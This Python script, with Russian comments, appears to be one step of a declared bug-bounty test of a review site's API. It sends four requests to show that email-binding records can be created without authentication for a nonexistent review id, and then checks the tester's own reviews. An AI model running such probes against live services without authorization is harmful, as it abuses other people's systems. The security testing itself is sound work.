#!/usr/bin/env python3
# step16d_blind.py — Шаг 16.6: границы канала (слепое создание записей + финальное состояние).
#
# Проверяем:
#   B1. add-mail-auth по НЕСУЩЕСТВУЮЩЕМУ id (999999999) без JWT -> 200 = запись не проверяет
#       существование отзыва (полностью слепой канал).
#   B2. retry-mail по тому же id -> 200 = запись реально создана для несуществующего отзыва.
#   B3. confirm-mail по тому же id с кодом 0000 -> 403 «неверный токен» = дошло до валидации.
#   B4. Финал: мои отзывы не изменились (username/message/hidden/is_spam/rating).
#
# Запросов: 4. Ничего не удаляем, писем на чужие адреса нет.
#
# Usage: python3 _tools/step16d_blind.py

import json
import os
import time

import requests

API = os.environ.get("API_BASE", "https://myreviews.dev/v1")
BB = os.environ.get("BB_HEADER", "X-Bug-Bounty: Al_x_Pv")
OUT = "_session/_tmp/step16d_blind.txt"
PAUSE = 2.5
GHOST = 999999999

_l = None


def log(*a):
    s = " ".join(str(x) for x in a) if a else ""
    print(s)
    if _l:
        _l.write(s + "\n")
        _l.flush()


def load_env(path=".env"):
    for raw in open(path, encoding="utf-8"):
        s = raw.strip()
        if not s or s.startswith("#") or "=" not in s:
            continue
        k, v = s.split("=", 1)
        k = k.strip()
        if not k.replace("_", "").isalnum():
            continue
        v = v.strip()
        if len(v) >= 2 and v[0] == v[-1] and v[0] in ('"', "'"):
            v = v[1:-1]
        os.environ.setdefault(k, v)


S = requests.Session()
S.headers.update({"X-Bug-Bounty": BB, "Accept": "application/json"})


def get(path, token=None):
    h = {"Authorization": f"Bearer {token}"} if token else {}
    r = S.get(f"{API}/{path}", headers=h, timeout=40)
    time.sleep(PAUSE)
    return r


def brief(r):
    try:
        j = r.json()
        if isinstance(j, dict):
            return f"{r.status_code} message={str(j.get('message'))[:90]!r}"
    except Exception:
        pass
    return f"{r.status_code} {r.text[:120]!r}"


def main():
    global _l
    os.makedirs("_session/_tmp", exist_ok=True)
    _l = open(OUT, "w", encoding="utf-8")
    load_env()
    T1 = os.environ["MR_ACC1_JWT"]
    E1 = os.environ["MR_ACC1_EMAIL"]

    log("=== STEP16.6: границы канала привязки почты ===")
    log("время:", time.strftime("%Y-%m-%dT%H:%M:%S%z"))
    log(f"несуществующий id={GHOST}")
    log("")

    res = {}

    log(f"### B1. add-mail-auth по НЕСУЩЕСТВУЮЩЕМУ id={GHOST}, БЕЗ JWT")
    r = get(f"review/add-mail-auth?id={GHOST}&email={E1}&name=Mr16ghost")
    res["B1 add-mail-auth ghost"] = r.status_code
    log("   ->", brief(r))

    log("")
    log(f"### B2. retry-mail по id={GHOST} — 200 => запись создана для несуществующего отзыва")
    r = get(f"review/retry-mail?id={GHOST}&email={E1}", T1)
    res["B2 retry ghost"] = r.status_code
    log("   ->", brief(r))

    log("")
    log(f"### B3. confirm-mail по id={GHOST}, код 0000")
    r = get(f"review/confirm-mail?id={GHOST}&email={E1}&token=0000", T1)
    res["B3 confirm ghost"] = r.status_code
    log("   ->", brief(r))

    log("")
    log("### B4. ФИНАЛ: состояние моих отзывов на 96978 (не изменилось?)")
    r = get("review/index?ReviewSearch[firm_id]=96978&per-page=50", T1)
    try:
        j = r.json()
        arr = j if isinstance(j, list) else []
        log(f"  http={r.status_code} отзывов={len(arr)}")
        for rv in arr:
            log(f"    id={rv.get('id')} username={rv.get('username')!r} rating={rv.get('rating')} "
                f"hidden={rv.get('hidden')} is_spam={rv.get('is_spam')} "
                f"message={str(rv.get('message'))[:40]!r}")
    except Exception as e:
        log(f"  {r.status_code} {r.text[:150]} ({e})")

    log("")
    log("### ИТОГ")
    for k, v in res.items():
        log(f"  {k:28s} {v}")
    log("")
    log("  B1=200 и B2=200 -> канал слепой: записи создаются для ЛЮБОГО id, без JWT")
    _l.close()


if __name__ == "__main__":
    main()
